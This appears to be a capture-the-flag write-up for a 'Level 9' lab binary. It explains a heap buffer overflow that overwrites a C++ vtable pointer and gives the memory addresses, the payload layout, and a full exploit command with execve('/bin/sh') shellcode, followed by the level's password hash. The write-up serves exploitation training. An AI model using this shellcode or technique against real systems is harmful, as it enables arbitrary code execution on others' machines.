# Level 9 – C++ Vtable Hijack

---

```text
README: Level 9 – C++ Vtable Hijack
Vulnerability Analysis
Target: ./level9

Type: Heap-based Buffer Overflow / C++ Vtable Hijacking.

The Flaw: The program allocates two 108-byte objects (Object A and Object B) of class N on the heap. The setAnnotation method uses memcpy to copy user input into Object A without bounds checking.

The Impact: By overflowing Object A, we overwrite the vptr (virtual table pointer) of Object B. When the program calls a virtual method on Object B, it follows our corrupted pointer to a "fake vtable" we've constructed in Object A.

Memory Map (GDB Verified)
Object A (Start): 0x0804a008

Object A (Buffer Start): 0x0804a00c (Where memcpy begins)

Object B (vptr): 0x0804a078

Overflow Offset: 108 bytes from buffer start to Object B's vptr.

Exploit Logic: The Double Dereference
The program executes call *%edx by following this chain:

Dereference 1: It reads the vptr of Object B (which we overwrite with 0x0804a00c).

Dereference 2: It looks at the address 0x0804a00c to find the function address.

Jump: It jumps to the address found in step 2.

Our Payload Strategy:

Byte 0-3: 0x0804a010 (Address of the shellcode starting right after this pointer).

Byte 4-26: Shellcode (23-byte execve("/bin/sh")).

Byte 27-107: Padding ("A" * 81).

Byte 108-111: 0x0804a00c (New vptr for Object B, pointing back to the start of our buffer).


cmd:
./level9 $(python -c 'print "\x10\xa0\x04\x08" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80" + "A"*81 + "\x0c\xa0\x04\x08"')

Conceptually, the buffer we write looks like:

```text
[fake vtable pointer] [shellcode] [padding] [overwritten real vptr]
```

- The overwritten vptr of Object B points back into our buffer (to `0x0804a00c`).
- At that address we place a single function pointer (`0x0804a010`) which points to our shellcode.


passwd:
f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728
```

Here:

- `"\x10\xa0\x04\x08"` is `0x0804a010` (the shellcode entry point).
- The next bytes are the 23‑byte `execve("/bin/sh")` shellcode.
- `"A"*81` pads the buffer up to the vptr of Object B.
- `"\x0c\xa0\x04\x08"` is `0x0804a00c`, which becomes the new vptr pointing into our fake vtable.
